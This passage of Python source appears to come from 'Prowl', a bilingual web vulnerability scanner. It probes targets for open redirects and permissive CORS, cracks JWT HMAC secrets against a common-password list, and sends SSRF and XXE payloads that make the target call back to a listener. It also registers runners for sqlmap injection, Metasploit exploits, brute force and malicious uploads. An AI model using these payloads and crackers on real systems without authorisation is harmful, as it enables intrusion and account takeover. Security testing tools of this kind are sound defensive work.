                         "Aucun paramètre ne ressemble à une cible de redirection, donc l'open redirect ne s'applique pas ici."),
                       "No redirect-like parameter name among: " + ", ".join(params) if params else "no parameters.")
    for name in targets:
        for payload in _REDIR_PAYLOADS:
            r, test_url = _send_param(p, params, name, payload)
            if r is None or r.status_code not in (301, 302, 303, 307, 308):
                continue
            loc = r.headers.get("Location", "")
            host = urlparse(loc if "//" in loc else "//" + loc).netloc.lower()
            if host.endswith(_REDIR_CANARY):
                return _result(
                    "present",
                    L(lang,
                      f"The {name} parameter controls where the site redirects: Prowl set it to an outside "
                      f"address and the server sent a redirect straight there ({loc}). This is an open redirect.",
                      f"Le paramètre {name} contrôle la redirection du site : Prowl l'a réglé sur une adresse "
                      f"externe et le serveur a renvoyé une redirection directe vers elle ({loc}). C'est un open redirect."),
                    f"{name}={payload} produced a {r.status_code} redirect to {loc}.",
                    reproduce=_repro(["curl", "-i", test_url]),
                    explain=L(lang,
                              "The server copies the parameter into the Location header without checking it, so any "
                              "external URL works — an attacker sends a link on your domain that bounces to theirs.",
                              "Le serveur copie le paramètre dans l'en-tête Location sans le vérifier, donc n'importe "
                              "quelle URL externe fonctionne — un attaquant envoie un lien sur votre domaine qui rebondit vers le sien."),
                    **G(lang, "open_redirect"),
                )
    return _result("not_present",
                   L(lang, "The redirect parameters did not send the browser to an outside address, so open redirect is unlikely.",
                     "Les paramètres de redirection n'ont pas envoyé le navigateur vers une adresse externe, donc l'open redirect est peu probable."),
                   "No redirect to the canary host.")


# ---- CORS: cross-origin resource sharing policy ----

_CORS_ORIGIN = "https://prowl-cors.example"


def cors_check(url, probe=None):
    probe = probe or {}
    lang = probe.get("_lang", "en")
    target = probe.get("url") or url
    try:
        r = requests.get(target, headers=dict(_hdrs(), Origin=_CORS_ORIGIN), timeout=15)
    except requests.RequestException as exc:
        return _result("error", L(lang, "The endpoint could not be reached to test CORS.",
                                  "Le point d'accès n'a pas pu être atteint pour tester CORS."), str(exc))
    acao = r.headers.get("Access-Control-Allow-Origin", "").strip()
    acac = r.headers.get("Access-Control-Allow-Credentials", "").strip().lower()
    reflected = acao == _CORS_ORIGIN
    wildcard = acao == "*"
    evidence = f"Access-Control-Allow-Origin: {acao or '(none)'}" + (f"; Access-Control-Allow-Credentials: {acac}" if acac else "")
    repro = _repro(["curl", "-s", "-D-", "-o/dev/null", "-H", f"Origin: {_CORS_ORIGIN}", target])
    if reflected and acac == "true":
        return _result(
            "present",
            L(lang,
              "The server reflects any origin and allows credentials: a malicious site can read this "
              "site's authenticated responses from a logged-in victim's browser.",
              "Le serveur reflète n'importe quelle origine et autorise les identifiants : un site malveillant "
              "peut lire les réponses authentifiées de ce site depuis le navigateur d'une victime connectée."),
            evidence, reproduce=repro,
            explain=L(lang,
                      f"Prowl sent Origin: {_CORS_ORIGIN}. The server echoed it back in Access-Control-Allow-Origin "
                      "and set Access-Control-Allow-Credentials: true, which together let any origin make credentialed reads.",
                      f"Prowl a envoyé Origin: {_CORS_ORIGIN}. Le serveur l'a renvoyé dans Access-Control-Allow-Origin "
                      "et a mis Access-Control-Allow-Credentials: true, ce qui ensemble permet à toute origine des lectures avec identifiants."),
            **G(lang, "cors_creds"),
        )
    if reflected or wildcard:
        return _result(
            "present",
            L(lang,
              "The server shares its responses with any origin, so another website can read what this "
              "endpoint returns in a visitor's browser.",
              "Le serveur partage ses réponses avec n'importe quelle origine, donc un autre site peut lire ce "
              "que ce point d'accès renvoie dans le navigateur d'un visiteur."),
            evidence, reproduce=repro,
            explain=L(lang,
                      "The response allows reads from any origin (a reflected Origin or a '*' wildcard). Without "
                      "credentials the exposure is limited to whatever this endpoint returns unauthenticated.",
                      "La réponse autorise les lectures depuis n'importe quelle origine (Origin reflétée ou joker « * »). "
                      "Sans identifiants, l'exposition se limite à ce que ce point d'accès renvoie sans authentification."),
            **G(lang, "cors"),
        )
    return _result("not_present",
                   L(lang, "The server did not share this response across origins, so CORS is not misconfigured here.",
                     "Le serveur n'a pas partagé cette réponse entre origines, donc CORS n'est pas mal configuré ici."),
                   evidence)


# ---- JWT: JSON Web Token analysis (offline — no server round-trip needed) ----

_JWT_SECRETS = ["secret", "password", "123456", "changeme", "admin", "jwt", "token", "key", "test",
                "your-256-bit-secret", "your_jwt_secret", "jwt_secret", "supersecret", "s3cr3t",
                "qwerty", "secretkey", "privatekey", "signature", "default", "root", "", "password123"]
_JWT_HASH = {"hs256": hashlib.sha256, "hs384": hashlib.sha384, "hs512": hashlib.sha512}


def _b64json(seg):
    try:
        return json.loads(base64.urlsafe_b64decode(seg + "=" * (-len(seg) % 4)))
    except Exception:
        return {}


def _jwt_crack(parts, alg):
    h = _JWT_HASH.get(alg)
    if not h:
        return None
    signing_input = (parts[0] + "." + parts[1]).encode()
    for secret in _JWT_SECRETS:
        sig = hmac.new(secret.encode(), signing_input, h).digest()
        if base64.urlsafe_b64encode(sig).rstrip(b"=").decode() == parts[2]:
            return secret or "(empty string)"
    return None


def jwt_analysis(url, probe=None):
    probe = probe or {}
    lang = probe.get("_lang", "en")
    token = (probe.get("token") or "").strip()
    parts = token.split(".")
    if len(parts) != 3:
        return _result("inconclusive", L(lang, "No JSON Web Token was available to analyse.",
                                         "Aucun jeton JWT n'était disponible à analyser."))
    header = _b64json(parts[0])
    if not isinstance(header, dict) or "alg" not in header:
        return _result("inconclusive", L(lang, "This value does not decode as a JSON Web Token.",
                                         "Cette valeur ne se décode pas comme un jeton JWT."))
    alg = str(header.get("alg", "")).lower()
    if alg == "none":
        return _result(
            "present",
            L(lang,
              "The token's header declares the 'none' algorithm — it carries no signature. An attacker can "
              "edit the payload (for example set admin) and the server accepts it unsigned.",
              "L'en-tête du jeton déclare l'algorithme « none » — il ne porte aucune signature. Un attaquant peut "
              "modifier le contenu (par exemple passer admin) et le serveur l'accepte sans signature."),
            f"JWT header alg={header.get('alg')!r}.",
            explain=L(lang, "With alg=none there is nothing to verify, so any forged payload is trusted.",
                      "Avec alg=none il n'y a rien à vérifier, donc tout contenu forgé est accepté."),
            **G(lang, "jwt"),
        )
    if alg.startswith("hs"):
        hit = _jwt_crack(parts, alg)
        if hit is not None:
            return _result(
                "present",
                L(lang,
                  f"The token is signed with HMAC and its secret is guessable: {hit}. Anyone who knows the "
                  "secret can forge a valid token for any user, including an administrator.",
                  f"Le jeton est signé en HMAC et son secret est devinable : {hit}. Quiconque connaît le secret "
                  "peut forger un jeton valide pour n'importe quel utilisateur, administrateur compris."),
                f"JWT {alg} signature verified with the secret {hit!r}.",
                explain=L(lang,
                          "Prowl recomputed the signature over the token's header and payload with a list of common "
                          f"secrets; {hit!r} reproduced the exact signature, so it is the signing key.",
                          "Prowl a recalculé la signature sur l'en-tête et le contenu du jeton avec une liste de secrets "
                          f"courants ; {hit!r} a reproduit la signature exacte, c'est donc la clé de signature."),
                **G(lang, "jwt"),
            )
    return _result(
        "not_present",
        L(lang,
          f"The token uses {alg or 'an unknown algorithm'} and no common secret reproduced its signature, so it "
          "is not trivially forgeable. Note that a JWT payload is only encoded, not encrypted — it is readable.",
          f"Le jeton utilise {alg or 'un algorithme inconnu'} et aucun secret courant n'a reproduit sa signature, il "
          "n'est donc pas trivialement falsifiable. À noter : le contenu d'un JWT est seulement encodé, pas chiffré — il est lisible."),
        f"JWT alg={alg}; not cracked by {len(_JWT_SECRETS)} common secrets.",
    )


# ----------------------------------------------------------------------------
# Out-of-band tests: blind SSRF and blind XXE. These never show in the response;
# the proof is that the target calls back to Prowl's own /oob listener. A per-test
# token is planted in the callback URL, with the injection point encoded in the
# path, so a hit tells us which input reached a server-side fetch or XML parser.
# ----------------------------------------------------------------------------

_OOB_WAIT = 8.0  # seconds to wait for the target to call back
_OOB_PARAM_RE = re.compile(r"/[pf]-([^/]+)")


def _oob_callback(oob_base, token, marker):
    """Build the callback URL the target is meant to fetch; the marker rides in the
    path so the hit reveals which input triggered it."""
    return f"{oob_base.rstrip('/')}/oob/{token}/{marker}"


def _oob_which_input(token):
    """Read back which injection point a callback came from, if the path carries it."""
    for h in oob.hits(token):
        m = _OOB_PARAM_RE.search(h.get("path", "") or "")
        if m:
            return m.group(1)
    return ""


def _no_callback_base(lang):
    return _result(
        "inconclusive",
        L(lang,
          "Prowl could not work out an address the target could call back to, so this out-of-band "
          "test cannot run here.",
          "Prowl n'a pas pu déterminer une adresse que la cible pourrait rappeler, ce test hors-bande "
          "ne peut donc pas s'exécuter ici."),
    )


def _oob_not_confirmed(lang, kind):
    """No callback arrived. For a blind test that means 'could not confirm', not
    'safe' — the target may simply have no network route back to Prowl."""
    return _result(
        "inconclusive",
        L(lang,
          f"No callback reached Prowl within {int(_OOB_WAIT)}s, so blind {kind} is not confirmed here. "
          "A blind test can only confirm, never rule out: if the target has no network path back to "
          "Prowl (for example a target on the internet while Prowl is on your LAN), it cannot call back "
          "even when vulnerable.",
          f"Aucun rappel n'a atteint Prowl en {int(_OOB_WAIT)}s, donc un {kind} en aveugle n'est pas "
          "confirmé ici. Un test en aveugle ne peut que confirmer, jamais exclure : si la cible n'a pas de "
          "route réseau vers Prowl (par exemple une cible sur Internet alors que Prowl est sur ton LAN), "
          "elle ne peut pas rappeler même si elle est vulnérable."),
    )


# Parameter names that typically carry a URL the server fetches (prioritised, but
# every present parameter is tried).
_SSRF_HINT = ("url", "uri", "link", "src", "source", "dest", "destination", "redirect",
              "next", "callback", "target", "host", "domain", "feed", "page", "path",
              "u", "image", "img", "load", "fetch", "proxy", "site", "data", "file",
              "document", "reference", "ref", "open", "api", "webhook", "endpoint")


def _ssrf_order(names):
    """URL-looking parameters first, then the rest; cap the count so a huge query
    string does not turn one test into dozens of requests."""
    hinted = [n for n in names if any(h in n.lower() for h in _SSRF_HINT)]
    rest = [n for n in names if n not in hinted]
    return (hinted + rest)[:20]


def _ssrf_report(lang, where, token):
    src = (oob.hits(token)[0] or {}).get("source", "")
    return _result(
        "present",
        L(lang,
          f"The server fetched a URL Prowl planted in {where}: a callback reached Prowl from the target. "
          "This is server-side request forgery — the server makes requests to URLs the input controls.",
          f"Le serveur est allé chercher une URL que Prowl a placée dans {where} : un rappel a atteint Prowl "
          "depuis la cible. C'est du SSRF — le serveur émet des requêtes vers des URL contrôlées par l'entrée."),
        L(lang,
          f"Callback received from {src or 'the target'} for token {token}.",
          f"Rappel reçu depuis {src or 'la cible'} pour le jeton {token}."),
        explain=L(lang,
                  f"Prowl placed a unique callback URL in {where} and the server fetched it, so the server "
                  "can be steered to request internal hosts and cloud metadata the same way.",
                  f"Prowl a placé une URL de rappel unique dans {where} et le serveur l'a récupérée : on peut "
                  "donc l'orienter de la même façon vers des hôtes internes et des métadonnées cloud."),
        **G(lang, "ssrf"),
    )


def ssrf_param(url, probe=None):
    probe = probe or {}
    lang = probe.get("_lang", "en")
    oob_base = probe.get("_oob_base") or ""
    if not oob_base:
        return _no_callback_base(lang)
    p, params = _query_params(url)
    if not params:
        return _result("inconclusive", L(lang, "This URL has no query parameters to test.",
                                         "Cette URL n'a aucun paramètre de requête à tester."))
    token = oob.new_token()
    for name in _ssrf_order(list(params)):
        _send_param(p, params, name, _oob_callback(oob_base, token, f"p-{name}"))
    if oob.wait_for_hit(token, timeout=_OOB_WAIT):
        hit = _oob_which_input(token)
        where = L(lang, f"parameter {hit}", f"le paramètre {hit}") if hit else \
            L(lang, "a parameter", "un paramètre")
        return _ssrf_report(lang, where, token)
    return _oob_not_confirmed(lang, "SSRF")


def ssrf_fields(url, probe=None):
    probe = probe or {}
    lang = probe.get("_lang", "en")
    oob_base = probe.get("_oob_base") or ""
    if not oob_base:
        return _no_callback_base(lang)
    action = probe.get("action") or probe.get("page") or url
    fields = [f for f in (probe.get("fields") or []) if f]
    if not fields:
        return _result("inconclusive", L(lang, "This form has no fields to test.",
                                         "Ce formulaire n'a aucun champ à tester."))
    token = oob.new_token()
    for name in _ssrf_order(fields):
        _send_field(action, probe.get("method"), fields, name,
                    _oob_callback(oob_base, token, f"f-{name}"))
    if oob.wait_for_hit(token, timeout=_OOB_WAIT):
        hit = _oob_which_input(token)
        where = L(lang, f"field {hit}", f"le champ {hit}") if hit else \
            L(lang, "a field", "un champ")
        return _ssrf_report(lang, where, token)
    return _oob_not_confirmed(lang, "SSRF")


# XML bodies that resolve an external entity pointing at the callback. The direct
# form proves classic XXE; the parameter-entity form catches the blind case where
# the entity cannot be echoed back.
def _xxe_direct(cb):
    return ('<?xml version="1.0" encoding="UTF-8"?>\n'
            f'<!DOCTYPE prowl [<!ENTITY xxe SYSTEM "{cb}">]>\n'
            '<prowl>&xxe;</prowl>')


def _xxe_param(cb):
    return ('<?xml version="1.0" encoding="UTF-8"?>\n'
            f'<!DOCTYPE prowl [<!ENTITY % xxe SYSTEM "{cb}"> %xxe;]>\n'
            '<prowl>ok</prowl>')


def _xxe_post(target, body):
    try:
        return requests.post(target, data=body.encode("utf-8"), timeout=15,
                             headers=_hdrs({"Content-Type": "application/xml"}),
                             allow_redirects=False)
    except requests.RequestException:
        return None


def xxe_probe(url, probe=None):
    probe = probe or {}
    lang = probe.get("_lang", "en")
    oob_base = probe.get("_oob_base") or ""
    if not oob_base:
        return _no_callback_base(lang)
    target = probe.get("action") or probe.get("endpoint") or probe.get("page") or url
    token = oob.new_token()
    _xxe_post(target, _xxe_direct(_oob_callback(oob_base, token, "d")))
    _xxe_post(target, _xxe_param(_oob_callback(oob_base, token, "p")))
    if oob.wait_for_hit(token, timeout=_OOB_WAIT):
        src = (oob.hits(token)[0] or {}).get("source", "")
        return _result(
            "present",
            L(lang,
              "The XML parser resolved an external entity Prowl supplied: the server fetched the callback "
              "URL from inside a submitted document. This is XXE — external entities are processed.",
              "Le parseur XML a résolu une entité externe fournie par Prowl : le serveur a récupéré l'URL de "
              "rappel depuis un document soumis. C'est du XXE — les entités externes sont traitées."),
            L(lang, f"Callback received from {src or 'the target'} for token {token}.",
              f"Rappel reçu depuis {src or 'la cible'} pour le jeton {token}."),
            reproduce=_repro(["curl", "-X", "POST", "-H", "Content-Type: application/xml",
                              "--data-binary", _xxe_direct(_oob_callback(oob_base, token, "d")), target]),
            explain=L(lang,
                      "Prowl posted an XML document whose DOCTYPE declares an external entity pointing at a "
                      "unique callback URL. The server resolved it and fetched the URL, which proves external "
                      "entities are processed — the same mechanism reads local files and reaches internal URLs.",
                      "Prowl a envoyé un document XML dont le DOCTYPE déclare une entité externe pointant vers "
                      "une URL de rappel unique. Le serveur l'a résolue et a récupéré l'URL, ce qui prouve que "
                      "les entités externes sont traitées — le même mécanisme lit des fichiers locaux et atteint "
                      "des URL internes."),
            **G(lang, "xxe"),
        )
    return _oob_not_confirmed(lang, "XXE")


RUNNERS = {
    ("query_param", "ssrf_param"): ssrf_param,
    ("form", "ssrf_fields"): ssrf_fields,
    ("xxe", "xxe_probe"): xxe_probe,
    ("query_param", "reflection_check"): reflection_check,
    ("service_cve", "cve_exploit"): cve_exploit,
    ("service_cve", "cred_test"): cred_test,
    ("query_param", "xss_param"): xss_param,
    ("query_param", "sqli_param"): sqli_param,
    ("query_param", "cmdi_param"): cmdi_param,
    ("query_param", "path_traversal"): path_traversal,
    ("query_param", "ssti_param"): ssti_param,
    ("query_param", "open_redirect"): open_redirect,
    ("form", "cmdi_fields"): cmdi_fields,
    ("form", "path_traversal_fields"): path_traversal_fields,
    ("form", "ssti_fields"): ssti_fields,
    ("cors", "cors_check"): cors_check,
    ("jwt", "jwt_analysis"): jwt_analysis,
    ("admin_endpoint", "exposure_check"): exposure_check,
    ("admin_endpoint", "default_credentials"): admin_default_credentials,
    ("admin_endpoint", "brute_force"): admin_brute_force,
    ("login_form", "session_analysis"): session_analysis,
    ("form", "sqli_fields"): form_sqli,
    ("login_form", "sqli_auth_bypass"): form_sqli,
    ("login_form", "default_credentials"): default_credentials,
    ("query_param", "idor_check"): idor_check,
    ("query_param", "authz_check"): authz_check,
    ("file_upload", "upload_type_check"): upload_type_check,
    ("file_upload", "malicious_upload"): malicious_upload,
    ("wordpress", "user_enum"): wp_user_enum,
    ("wordpress", "plugin_theme_enum"): wp_plugin_theme_enum,
    ("wordpress", "version_cve_lookup"): wp_version_cve,
    ("wordpress", "login_bruteforce"): wp_login_bruteforce,
    ("version_disclosure", "cve_lookup"): cve_lookup_general,
    ("session_cookie", "session_check"): session_check,
    ("form", "csrf_check"): csrf_check,
    ("login_form", "csrf_check"): csrf_check,
    ("form", "xss_fields"): form_xss,
    ("form", "field_mapping"): field_mapping,
    ("login_form", "username_enumeration"): username_enumeration,
    ("login_form", "brute_force"): brute_force,
    ("query_param", "sqli_prove"): sqli_prove,
    ("form", "sqli_prove"): sqli_prove,
    ("login_form", "sqli_prove"): sqli_prove,
    ("nuclei", "nuclei_replay"): nuclei_replay_runner,
}


def runnable_now():
    """Which (finding_type, attack_id) steps can run given the installed tools."""
    caps = [
        ("query_param", "reflection_check"),  # pure Python, always available
        ("query_param", "xss_param"),
        ("query_param", "cmdi_param"),
        ("query_param", "path_traversal"),
        ("query_param", "ssti_param"),
        ("query_param", "open_redirect"),
        ("query_param", "ssrf_param"),
        ("form", "ssrf_fields"),
        ("xxe", "xxe_probe"),
        ("form", "cmdi_fields"),
        ("form", "path_traversal_fields"),
        ("form", "ssti_fields"),
        ("cors", "cors_check"),
        ("jwt", "jwt_analysis"),
        ("admin_endpoint", "exposure_check"),
        ("admin_endpoint", "default_credentials"),
        ("admin_endpoint", "brute_force"),
        ("login_form", "session_analysis"),
        ("login_form", "default_credentials"),
        ("query_param", "idor_check"),
        ("query_param", "authz_check"),
        ("file_upload", "upload_type_check"),
        ("file_upload", "malicious_upload"),
        ("wordpress", "user_enum"),
        ("wordpress", "plugin_theme_enum"),
        ("wordpress", "version_cve_lookup"),
        ("wordpress", "login_bruteforce"),
        ("version_disclosure", "cve_lookup"),
        ("session_cookie", "session_check"),
        ("form", "csrf_check"),
        ("login_form", "csrf_check"),
        ("form", "xss_fields"),
        ("form", "field_mapping"),
        ("login_form", "username_enumeration"),
        ("login_form", "brute_force"),
        # Always clickable: when Metasploit is absent the runner says so.
        ("service_cve", "cve_exploit"),
        ("service_cve", "cred_test"),
    ]
    if which("sqlmap"):
        caps += [
            ("query_param", "sqli_param"),
            ("form", "sqli_fields"),
            ("login_form", "sqli_auth_bypass"),
            ("query_param", "sqli_prove"),
            ("form", "sqli_prove"),
            ("login_form", "sqli_prove"),
        ]
    if which("nuclei"):
        caps += [("nuclei", "nuclei_replay")]
    return caps


def run_test(finding_type, attack_id, url, probe=None, level=2, lang="en", auth=None,
             oob_base=""):
    lang = "fr" if lang == "fr" else "en"
    fn = RUNNERS.get((finding_type, attack_id))
    if not fn:
        return _result("unsupported", L(lang, "This test is not wired yet.",
                                        "Ce test n'est pas encore branché."))
    opts = dict(probe or {})
    opts["_level"] = max(1, min(5, int(level or 2)))  # sqlmap level, clamped 1-5
    opts["_lang"] = lang
    opts["_oob_base"] = oob_base or ""  # callback base for out-of-band tests (SSRF/XXE)
    token = _AUTH.set(_normalize_auth(auth))
    try:
        return fn(url, opts)
    except Exception as exc:  # a runner must never crash the request
        return _result("error", L(lang, "The test could not run.", "Le test n'a pas pu s'exécuter."), str(exc))
    finally:
        _AUTH.reset(token)


def _normalize_auth(auth):
    """Clean the auth payload coming from the UI into {cookie, headers}."""
    if not auth or not isinstance(auth, dict):
        return {}
    cookie = (auth.get("cookie") or "").strip()
    headers = {}
    for k, v in (auth.get("headers") or {}).items():
        if k and v:
            headers[str(k).strip()] = str(v).strip()
    return {"cookie": cookie, "headers": headers}
